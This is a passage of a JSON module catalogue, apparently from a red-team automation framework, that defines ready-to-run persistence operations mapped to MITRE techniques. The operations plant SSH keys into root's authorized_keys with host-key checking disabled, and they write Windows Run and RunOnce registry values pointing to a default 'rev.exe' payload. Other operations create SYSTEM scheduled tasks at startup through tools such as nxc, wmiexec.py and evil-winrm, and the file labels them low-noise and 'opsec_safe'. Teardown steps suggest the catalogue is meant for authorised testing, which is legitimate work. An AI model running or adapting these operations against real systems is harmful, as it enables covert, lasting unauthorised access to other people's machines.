              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
          "binary": "ssh",
          "args": [
            "-o",
            "StrictHostKeyChecking=no",
            "root@{rhost}",
            "mkdir -p ~/.ssh && cat >> ~/.ssh/authorized_keys"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Root Auth Verify",
          "label": "Root Auth Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ssh_authorized_keys_root_auth_verify_ssh.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
          "binary": "ssh",
          "args": [
            "-i",
            "{key}",
            "-o",
            "BatchMode=yes",
            "-o",
            "StrictHostKeyChecking=no",
            "root@{rhost}",
            "whoami"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Dedicated Key Generate",
          "label": "Dedicated Key Generate",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ssh_authorized_keys_dedicated_key_generate_ssh_keygen.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
          "binary": "ssh-keygen",
          "args": [
            "-t",
            "ed25519",
            "-f",
            "{artifacts}/tsupd_key",
            "-N",
            "\"\"",
            "-C",
            "tsupd"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Authorized Keys Readback",
          "label": "Authorized Keys Readback",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ssh_authorized_keys_authorized_keys_readback_ssh.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
          "binary": "ssh",
          "args": [
            "-o",
            "StrictHostKeyChecking=no",
            "{username}@{rhost}",
            "cat ~/.ssh/authorized_keys"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Host Key Pin",
          "label": "Host Key Pin",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ssh_authorized_keys_host_key_pin_ssh_keyscan.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
          "binary": "ssh-keyscan",
          "args": [
            "{rhost}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Permit Root Check",
          "label": "Permit Root Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ssh_authorized_keys_permit_root_check_grep.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-i",
            "permitrootlogin",
            "/etc/ssh/sshd_config"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Restricted Key Plant",
          "label": "Restricted Key Plant",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ssh_authorized_keys_restricted_key_plant_ssh.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
          "binary": "ssh",
          "args": [
            "-o",
            "StrictHostKeyChecking=no",
            "{username}@{rhost}",
            "cat {key} >> ~/.ssh/authorized_keys"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Key Fingerprint Verify",
          "label": "Key Fingerprint Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ssh_authorized_keys_key_fingerprint_verify_ssh_keygen.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
          "binary": "ssh-keygen",
          "args": [
            "-l",
            "-f",
            "{key}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Key Reuse Sweep",
          "label": "Key Reuse Sweep",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ssh_authorized_keys_key_reuse_sweep_ssh.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
          "binary": "ssh",
          "args": [
            "-o",
            "BatchMode=yes",
            "-o",
            "StrictHostKeyChecking=no",
            "{username}@10.0.0.10",
            "id"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Key Teardown",
          "label": "Key Teardown",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_ssh_authorized_keys_key_teardown_ssh.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
          "binary": "ssh",
          "args": [
            "-o",
            "StrictHostKeyChecking=no",
            "{username}@{rhost}",
            "sed -i \"/tsupd/d\" ~/.ssh/authorized_keys"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "persistence.registry-run-keys",
      "phase": "persistence",
      "label": "REGISTRY RUN KEYS",
      "summary": "Install and verify Windows registry run-key persistence",
      "risk": "R2",
      "noise": "low",
      "mitre": [
        "T1543",
        "T1547"
      ],
      "platforms": [
        "linux",
        "windows"
      ],
      "privileges": [
        "user"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "persistence:record"
      ],
      "inputs": [
        {
          "key": "rhost",
          "type": "target",
          "required": true
        },
        {
          "key": "username",
          "type": "username",
          "required": true
        },
        {
          "key": "password",
          "type": "password",
          "required": true
        },
        {
          "key": "payload",
          "type": "file",
          "required": false,
          "default": "C:\\\\Windows\\\\Temp\\\\rev.exe"
        }
      ],
      "operations": [
        {
          "name": "HKLM Run Write",
          "label": "HKLM Run Write",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_registry_run_keys_hklm_run_write_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "reg",
            "-o",
            "ACTION=write,KEY=HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run,VALUE=TSecUpdate,DATA={payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "HKLM Run Readback",
          "label": "HKLM Run Readback",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_registry_run_keys_hklm_run_readback_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "reg",
            "-o",
            "ACTION=read,KEY=HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run,VALUE=TSecUpdate"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "HKCU Run Write",
          "label": "HKCU Run Write",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_registry_run_keys_hkcu_run_write_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "reg",
            "-o",
            "ACTION=write,KEY=HKCU\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run,VALUE=TSecUpdate,DATA={payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "RunOnce Write",
          "label": "RunOnce Write",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_registry_run_keys_runonce_write_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "reg",
            "-o",
            "ACTION=write,KEY=HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\RunOnce,VALUE=TSecOnce,DATA={payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Remote Run Add",
          "label": "Remote Run Add",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_registry_run_keys_remote_run_add_reg_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "reg.py",
          "args": [
            "{rhost}/{username}:{password}",
            "add",
            "-keyName",
            "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run",
            "-v",
            "TSecUpdate",
            "-vd",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Remote Run Query",
          "label": "Remote Run Query",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_registry_run_keys_remote_run_query_reg_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "reg.py",
          "args": [
            "{rhost}/{username}:{password}",
            "query",
            "-keyName",
            "HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Run Key Reg Query",
          "label": "Run Key Reg Query",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_registry_run_keys_run_key_reg_query_wmiexec_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "wmiexec.py",
          "args": [
            "{rhost}/{username}:{password}",
            "reg query HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "WinRM Run Key Read",
          "label": "WinRM Run Key Read",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_registry_run_keys_winrm_run_key_read_evil_winrm.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "evil-winrm",
          "args": [
            "-i",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-e",
            "reg query HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Run Key Teardown",
          "label": "Run Key Teardown",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_registry_run_keys_run_key_teardown_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "reg",
            "-o",
            "ACTION=delete,KEY=HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run,VALUE=TSecUpdate"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Winlogon Shell Check",
          "label": "Winlogon Shell Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_registry_run_keys_winlogon_shell_check_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "reg",
            "-o",
            "ACTION=read,KEY=HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows NT\\\\CurrentVersion\\\\Winlogon,VALUE=Shell"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Userinit Check",
          "label": "Userinit Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_registry_run_keys_userinit_check_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "reg",
            "-o",
            "ACTION=read,KEY=HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows NT\\\\CurrentVersion\\\\Winlogon,VALUE=Userinit"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Compat Run Read",
          "label": "Compat Run Read",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_registry_run_keys_compat_run_read_crackmapexec.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "crackmapexec",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "reg",
            "-o",
            "ACTION=read,KEY=HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "persistence.scheduled-task-windows",
      "phase": "persistence",
      "label": "SCHEDULED TASK WINDOWS",
      "summary": "Install and verify Windows scheduled task persistence",
      "risk": "R2",
      "noise": "low",
      "mitre": [
        "T1543",
        "T1547"
      ],
      "platforms": [
        "linux",
        "windows"
      ],
      "privileges": [
        "user"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "persistence:record"
      ],
      "inputs": [
        {
          "key": "rhost",
          "type": "target",
          "required": true
        },
        {
          "key": "username",
          "type": "username",
          "required": true
        },
        {
          "key": "password",
          "type": "password",
          "required": true
        },
        {
          "key": "task",
          "type": "text",
          "required": false,
          "default": "TSecUpdate"
        },
        {
          "key": "payload",
          "type": "file",
          "required": false,
          "default": "C:\\\\Windows\\\\Temp\\\\rev.exe"
        }
      ],
      "operations": [
        {
          "name": "Task Create",
          "label": "Task Create",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_scheduled_task_windows_task_create_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "task",
              "type": "text",
              "required": false,
              "default": "",
              "help": "task"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "schtask",
            "-o",
            "ACTION=create,NAME={task},COMMAND={payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Task List",
          "label": "Task List",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_scheduled_task_windows_task_list_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "task",
              "type": "text",
              "required": false,
              "default": "",
              "help": "task"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "schtask",
            "-o",
            "ACTION=list"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Task Run Now",
          "label": "Task Run Now",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_scheduled_task_windows_task_run_now_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "task",
              "type": "text",
              "required": false,
              "default": "",
              "help": "task"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "schtask",
            "-o",
            "ACTION=run,NAME={task}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Task Delete",
          "label": "Task Delete",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_scheduled_task_windows_task_delete_nxc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "task",
              "type": "text",
              "required": false,
              "default": "",
              "help": "task"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "nxc",
          "args": [
            "smb",
            "{rhost}",
            "-u",
            "{username}",
            "-p",
            "{password}",
            "-M",
            "schtask",
            "-o",
            "ACTION=delete,NAME={task}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "At Task Exec",
          "label": "At Task Exec",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_scheduled_task_windows_at_task_exec_atexec_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "task",
              "type": "text",
              "required": false,
              "default": "",
              "help": "task"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "atexec.py",
          "args": [
            "{rhost}/{username}:{password}",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Schtasks Create Shell",
          "label": "Schtasks Create Shell",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_scheduled_task_windows_schtasks_create_shell_wmiexec_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "task",
              "type": "text",
              "required": false,
              "default": "",
              "help": "task"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "wmiexec.py",
          "args": [
            "{rhost}/{username}:{password}",
            "schtasks /create /tn {task} /tr {payload} /sc onstart /ru system /f"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "low",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Schtasks Query Shell",
          "label": "Schtasks Query Shell",
          "timeout": 600,
          "parser": "lines",
          "out_file": "persistence_scheduled_task_windows_schtasks_query_shell_wmiexec_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "username",
              "type": "text",
              "required": false,
              "default": "",
              "help": "username"
            },
            {
              "key": "password",
              "type": "text",
              "required": false,
              "default": "",
              "help": "password"
            },
            {
              "key": "task",
              "type": "text",
              "required": false,
              "default": "",
              "help": "task"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "wmiexec.py",
          "args": [
            "{rhost}/{username}:{password}",
            "schtasks /query /tn {task} /v /fo list"
          ],
